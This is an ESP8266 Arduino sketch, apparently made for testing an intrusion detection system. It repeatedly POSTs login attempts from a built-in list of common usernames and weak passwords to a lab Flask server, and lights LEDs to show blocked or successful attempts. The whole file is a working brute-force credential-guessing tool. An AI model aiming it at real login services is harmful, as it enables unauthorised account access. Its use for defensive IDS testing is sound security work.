/*
 * ESP8266 Real-time Attacker for IDS/IDPS Testing
 * 
 * This hardware-based attacker performs brute force login attempts
 * to test your Intrusion Detection and Prevention System.
 * 
 * Components:
 *  - ESP8266 (NodeMCU or Wemos D1 Mini)
 *  - Blue LED: Attack blocked (HTTP 403)
 *  - White LED: Attack successful (HTTP 200)
 *  - 2x 220Ω resistors
 */

#include <ESP8266WiFi.h>
#include <WiFiClient.h>
#include <ESP8266HTTPClient.h>

// ======== WiFi Configuration ========
const char* ssid = "YOUR_WIFI_SSID";        
const char* password = "YOUR_WIFI_PASSWORD"; 

// ======== Server Configuration ========
const char* server = "http://172.16.169.157:5000";  // Replace with your Flask server IP

// ======== LED Pins ========
#define BLUE_LED D5   // Blue LED: Attack Blocked
#define WHITE_LED D6  // White LED: Attack Successful

// ======== Attack Credentials ========
String usernames[] = {"admin", "user", "test", "root", "guest"};
String passwords[] = {"123", "admin", "pass", "password", "test", "123456", "qwerty"};

void setup() {
  Serial.begin(115200);
  Serial.println("\n=== ESP8266 IDS Attacker Initialized ===");

  pinMode(BLUE_LED, OUTPUT);
  pinMode(WHITE_LED, OUTPUT);
  digitalWrite(BLUE_LED, LOW);
  digitalWrite(WHITE_LED, LOW);

  Serial.printf("Connecting to WiFi: %s", ssid);
  WiFi.begin(ssid, password);

  while (WiFi.status() != WL_CONNECTED) {
    delay(500);
    Serial.print(".");
  }

  Serial.println("\n✅ Connected to WiFi!");
  Serial.printf("📍 Local IP: %s\n", WiFi.localIP().toString().c_str());
  Serial.printf("🎯 Target Server: %s\n", server);
  Serial.println("🚀 Starting attack simulation...\n");
}

void loop() {
  static int ui = 0;
  static int pi = 0;

  if (WiFi.status() == WL_CONNECTED) {
    WiFiClient client;
    HTTPClient http;

    if (http.begin(client, server)) {
      http.addHeader("Content-Type", "application/x-www-form-urlencoded");
      http.addHeader("User-Agent", "ESP8266-Attacker/1.0");

      String postData = "username=" + usernames[ui] + "&password=" + passwords[pi];
      int httpCode = http.POST(postData);

      Serial.printf("[ATTACK] %s:%s → HTTP %d", 
                    usernames[ui].c_str(), 
                    passwords[pi].c_str(), 
                    httpCode);

      if (httpCode == 200) {
        digitalWrite(BLUE_LED, LOW);
        digitalWrite(WHITE_LED, HIGH);
        Serial.println(" ✅ SUCCESS");
      } 
      else if (httpCode == 403) {
        digitalWrite(WHITE_LED, LOW);
        digitalWrite(BLUE_LED, HIGH);
        Serial.println(" 🚫 BLOCKED");
      } 
      else if (httpCode == 401) {
        digitalWrite(BLUE_LED, LOW);
        digitalWrite(WHITE_LED, LOW);
        Serial.println(" ❌ INVALID");
      } 
      else {
        digitalWrite(BLUE_LED, HIGH);
        digitalWrite(WHITE_LED, HIGH);
        Serial.printf(" ⚠️ ERROR (%d)\n", httpCode);
      }

      delay(300);
      digitalWrite(BLUE_LED, LOW);
      digitalWrite(WHITE_LED, LOW);

      http.end();
    } else {
      Serial.println("[ERROR] HTTP connection failed!");
    }
  } else {
    Serial.println("[ERROR] WiFi disconnected! Reconnecting...");
    WiFi.begin(ssid, password);
    delay(5000);
    return;
  }

  // Next combination
  pi++;
  if (pi >= sizeof(passwords) / sizeof(passwords[0])) {
    pi = 0;
    ui++;
    if (ui >= sizeof(usernames) / sizeof(usernames[0])) {
      ui = 0;
      Serial.println("🔄 Completed full cycle, restarting...");
    }
  }

  delay(1000);
}
